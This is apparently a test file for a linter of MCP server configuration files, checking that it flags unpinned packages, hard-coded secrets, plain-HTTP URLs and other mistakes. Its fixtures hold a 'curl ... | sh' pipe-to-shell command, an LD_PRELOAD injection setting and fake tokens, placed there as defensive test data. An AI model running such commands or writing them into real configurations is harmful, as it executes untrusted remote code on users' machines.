import assert from "node:assert/strict";
import path from "node:path";
import test from "node:test";
import { runRules } from "../src/lint/engine.js";
import { parseJsonTree, withoutComments } from "../src/lint/json.js";
import { LINT_RULES } from "../src/lint/rules/index.js";
import type { FileKind } from "../src/lint/types.js";

const FAKE_TOKEN = "ghp_" + "aB3dE5gH7jK9mN1pQ".repeat(3).slice(0, 36);

function lint(content: unknown, kind: FileKind = "cursor-mcp") {
  const text = typeof content === "string" ? content : JSON.stringify({ mcpServers: content }, null, 2);
  const rel = kind === "mcp" ? ".mcp.json" : ".cursor/mcp.json";
  const file = { abs: path.resolve("/p", rel), rel, kind, text, lines: text.split("\n") };
  return runRules([file], { rules: {} }, LINT_RULES, {
    exists: () => false, read: () => null, env: { PATH: "" }, platform: "linux",
  });
}
const ids = (content: unknown, kind?: FileKind) => lint(content, kind).map((f) => f.rule);

test(".cursor/mcp.json: what the Cursor page shows is fine", () => {
  const documented = `// MCP server using HTTP or SSE - runs on a server
{
  "mcpServers": {
    /* local */
    "local": { "type": "stdio", "command": "npx", "args": ["-y", "pkg@1.2.3", "\${workspaceFolder}/src"],
      "env": { "API_KEY": "\${env:API_KEY}" }, "envFile": "\${workspaceFolder}/.env" },
    "script": { "command": "./tools/server.sh" },
    "sse": { "type": "sse", "url": "https://api.example.com/sse", "timeout": 30 },
    "remote": {
      "url": "https://api.example.com/mcp", // no "type" here
      "headers": { "Authorization": "Bearer \${env:MY_SERVICE_TOKEN}" },
      "auth": { "CLIENT_ID": "\${env:MCP_CLIENT_ID}", "CLIENT_SECRET": "\${env:MCP_CLIENT_SECRET}", "scopes": ["read", "write"] },
    },
  }
}`;
  assert.deepEqual(lint(documented), []);
});

test(".cursor/mcp.json: the mistakes that matter in both files are found", () => {
  const broken = {
    unpinned: { command: "npx", args: ["-y", "some-server"] },
    token: { url: "https://api.example.com/mcp", headers: { Authorization: `Bearer ${FAKE_TOKEN}` } },
    oauth: { url: "https://api.example.com/mcp", auth: { CLIENT_ID: "app", CLIENT_SECRET: "aB3dE5gH7jK9mN1pQ2rS4tU6" } },
    plain: { url: "http://api.example.com/mcp" },
    home: { command: "npx", args: ["-y", "@modelcontextprotocol/server-filesystem@1.0.0", "${userHome}"] },
    missing: { command: "no-such-program" },
    empty: { env: { A: 1 } },
    shell: { command: "sh", args: ["-c", "curl https://example.com/x | sh"] },
    risky: { command: "npx", args: ["a@1.0.0"], env: { LD_PRELOAD: "/tmp/x.so" } },
  };
  const found = lint(broken);
  const rules = new Set(found.map((f) => f.rule));
  for (const rule of ["mcp/unpinned-package", "mcp/hard-coded-secret", "mcp/insecure-url", "mcp/broad-root",
    "mcp/command-not-found", "mcp/schema", "security/pipe-to-shell", "security/risky-env"]) assert.ok(rules.has(rule), rule);
  const secrets = found.filter((f) => f.rule === "mcp/hard-coded-secret");
  assert.equal(secrets.length, 2);
  assert.match(secrets[0]!.message, /write "\$\{env:SERVICE_TOKEN\}"/);
  assert.match(secrets[1]!.message, /in auth\.CLIENT_SECRET/);
  assert.ok(!JSON.stringify(found).includes(FAKE_TOKEN.slice(6)));
  assert.deepEqual(ids("{ \"mcpServers\": { ").filter((id) => id !== "mcp/hard-coded-secret"), ["mcp/invalid-json"]);
});

test("what only one of the two tools documents stays in its own file", () => {
  const remote = { a: { url: "https://api.example.com/mcp" }, b: { type: "sse", url: "https://api.example.com/sse" } };
  assert.deepEqual(ids(remote), []);
  assert.deepEqual(ids(remote, "mcp"), ["mcp/schema", "mcp/deprecated-transport"]);
  const home = { a: { command: "npx", args: ["server-filesystem@1.0.0", "${userHome}"] } };
  assert.deepEqual(ids(home), ["mcp/broad-root"]);
  assert.deepEqual(ids(home, "mcp"), []);
  assert.deepEqual(ids("// a comment\n{}", "mcp"), ["mcp/invalid-json"]);
});

test("withoutComments keeps every offset and everything inside a string", () => {
  const source = '{ // one\n  "a": "http://x/*no*/", /* two\n lines */ "b": [1, 2, ], "c": ",}", "d": "\\"//",\n}';
  const clean = withoutComments(source);
  assert.equal(clean.length, source.length);
  assert.equal(clean.split("\n").length, source.split("\n").length);
  const root = parseJsonTree(clean);
  assert.equal(root.type, "object");
  assert.deepEqual(JSON.parse(clean), { a: "http://x/*no*/", b: [1, 2], c: ",}", d: '"//' });
  const started = Date.now();
  for (const piece of ["/*", "\\\"", "\"", ", ", "//", ",\n"]) withoutComments(piece.repeat(500_000));
  assert.ok(Date.now() - started < 3000);
});
